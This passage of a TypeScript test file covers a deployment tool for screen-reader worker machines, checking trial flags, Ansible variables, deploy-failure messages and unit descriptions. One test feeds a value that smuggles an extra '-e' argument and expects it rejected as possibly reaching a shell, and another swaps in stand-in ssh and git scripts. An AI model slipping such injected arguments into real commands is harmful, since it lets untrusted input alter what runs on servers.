  assert.match(trialFlags({ trialNvda: "latest" }) ?? "", /an NVDA release/);
  assert.match(trialFlagsRefusal({ chosen: "deploy.yml", trial: undefined, trialCore: undefined, trialNvda: "2026.3.2", limitFlag: undefined, layerRefs: [] }) ?? "", /--trial-nvda without --trial/);
  assert.equal(trialAsked({ trial: "nvda-worker@0.19.0", trialCore: TRIAL_CORE, owner: "A11-813", trialNvda: "2026.3.2" })?.nvda, "2026.3.2");
  assert.equal(trialExtraVars({ version: "0.19.0", code: "abc", nvda: "2026.3.2" }), " -e a11y_trial_version=0.19.0 -e a11y_trial_code=abc -e a11y_trial_nvda=2026.3.2");
  assert.equal(trialExtraVars({ version: "0.19.0", code: "abc" }), " -e a11y_trial_version=0.19.0 -e a11y_trial_code=abc", "without the flag nothing changes");
  assert.throws(() => trialExtraVars({ version: "0.19.0", code: "abc", nvda: "2026.3.2 -e x=1" }), /may reach a shell/);
});

test("A11-813: a trial deploy installs its NVDA through the role's nvda.yml before the worker restarts, and only when one is named", () => {
  const deploy = readFileSync(new URL("../ansible/deploy.yml", import.meta.url), "utf8");
  const task = deploy.indexOf("tasks_from: nvda.yml");
  assert.ok(task > 0 && task < deploy.indexOf("import_tasks: tasks/restart-worker.yml"));
  assert.match(deploy.slice(task, task + 200), /when: a11y_trial_nvda is defined/);
  const role = readFileSync(new URL("../ansible/roles/worker/tasks/nvda.yml", import.meta.url), "utf8");
  assert.match(role, /worker_nvda_wanted: "\{\{ a11y_trial_nvda \| default\(worker_fleet_pins\.nvda\.version\) \}\}"/);
  assert.match(role, /version: "\{\{ worker_nvda_wanted \}\}"/);
});

test("A11-835: a trial's records carry the NVDA it named, and null when it named none", () => {
  const trial = { package: "@a11ign/screenreader-worker", version: "0.26.0", code: "5936b67530156a24", core: TRIAL_CORE };
  const on = { boxes: ["a11y-worker-6"], owner: "A11-813", startedAt: "2026-12-22T10:44:52.714Z" };
  assert.deepEqual(trialRecordsOf({ ...trial, nvda: "2026.3.2" }, on), [{ box: "a11y-worker-6", owner: "A11-813", release: "@a11ign/screenreader-worker@0.26.0", code: trial.code, core: TRIAL_CORE, nvda: "2026.3.2", startedAt: on.startedAt }]);
  assert.equal(trialRecordsOf(trial, on)[0]?.nvda, null);
});

test("A11-846: a deploy names the boxes it reached and did not read back, and says when their trial records are kept", () => {
  const line = (box: string, failed = 0) => `${box} : ok=16 changed=2 unreachable=0 failed=${failed}`;
  const report = "ok: [a11y-worker-3] => \n    msg: a11y-worker-3 at abc serving d27e9c0806f878a2 (expected d27e9c0806f878a2)";
  const log = ["PLAY RECAP *****", line("a11y-worker-1"), line("a11y-worker-2"), line("a11y-worker-9", 1)].join("\n");
  const mixed = "NOT read back: a11y-worker-1, a11y-worker-2, a11y-worker-9: the deploy failed on a11y-worker-9 "
    + "and the play ended before it reported what the others serve, so they may still run the code they had.";
  assert.equal(notReadBackMessage({ log, records: [{ box: "a11y-worker-2" }, { box: "a11y-worker-9" }] }),
    `${mixed} Trial records kept: a11y-worker-2, a11y-worker-9. Fix a11y-worker-9, then deploy again.`);
  assert.equal(notReadBackMessage({ log, records: [{ box: "a11y-worker-12" }] }), `${mixed} Fix a11y-worker-9, then deploy again.`);
  assert.equal(notReadBackMessage({ log: ["PLAY RECAP *****", line("a11y-worker-1"), line("a11y-worker-2")].join("\n"), records: [] }),
    "NOT read back: a11y-worker-1, a11y-worker-2: the play ended before it reported what they serve, so they may still run the code they had. Deploy again.");
  assert.equal(notReadBackMessage({ log: ["PLAY RECAP *****", line("a11y-worker-9", 1)].join("\n"), records: [] }),
    "NOT read back: a11y-worker-9: the deploy failed there, so it may still run the code it had. Fix a11y-worker-9, then deploy again.");
  assert.equal(notReadBackMessage({ log: [report, "PLAY RECAP *****", line("a11y-worker-3")].join("\n"), records: [] }), null);
});

test("A11-1072: deploy.yml's unit is started with a description of its own, a trial's another, and another play's with none", () => {
  const pin = "7e751f5682c1ad35280e24ca424bab3023fc3a40";
  assert.match(startUnitObserved({ chosen: "deploy.yml", pin }).command, / --description=a11y-deploy:put-back:2026-12-28T00:00:00\.000Z --setenv=ANSIBLE_CONFIG/);
  assert.doesNotMatch(startUnitObserved({ chosen: "provision-role.yml", pin }).command, /--description/);
});

test("A11-1072: run as the entry point, --record-put-back asks the control plane for the unit and does nothing a deploy does", () => {
  const dir = mkdtempSync(join(tmpdir(), "a11-1072-entry-"));
  try {
    const ran = join(dir, "ran.log");
    // Stand-ins first on PATH: nothing leaves this machine, and every command the run starts is written down. ssh answers nothing.
    for (const [tool, status] of [["ssh", 0], ["gh", 1], ["git", 1], ["pnpm", 1], ["npm", 1]] as const) {
      writeFileSync(join(dir, tool), `#!/bin/sh\nfor last; do :; done\nprintf '%s: %s\\n' ${tool} "$last" >> '${ran}'\nexit ${status}\n`, { mode: 0o755 });
    }
    const result = spawnSync(process.execPath, [fileURLToPath(new URL("./fleet-playbook.ts", import.meta.url)), "--playbook=deploy.yml", "--record-put-back"], {
      encoding: "utf8", timeout: 60_000,
      // 192.0.2.1 is a documentation address, so this machine is never taken for the control plane.
      env: { PATH: `${dir}:${dirname(process.execPath)}:/usr/bin:/bin`, HOME: dir, A11Y_CONTROL_HOST: "192.0.2.1", A11Y_PVE_KEY: join(dir, "key") },
    });
    assert.match(result.stderr, /REFUSING --record-put-back: the unit's state could not be read/);
    assert.equal(result.status, 2);
    assert.equal(readFileSync(ran, "utf8"), `ssh: ${deployRunsCommand()}\n`);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("A11-1072: a trial's unit is marked as a trial", () => {
  const calls: string[] = [];
  startPlaybookUnit({ chosen: "deploy.yml", limitFlag: "a11y-worker-6", serialFlag: undefined, allowEdgeDowngrade: false, apply: false,
    displayMode: undefined, layerCommits: {}, aim: { addresses: {}, workers: [] }, startedAt: "2026-12-28T00:00:00.000Z",
    trial: { package: "@a11ign/nvda-worker", version: "0.19.0", code: "d1c98aa032198754", core: "7".repeat(40) } },
  { ssh: (command) => { calls.push(command); return ""; }, declaredCore: () => "1".repeat(40) });
  assert.match(calls.find((call) => call.includes("ansible-playbook")) ?? "", / --description=a11y-deploy:trial:2026-12-28T00:00:00\.000Z /);
});
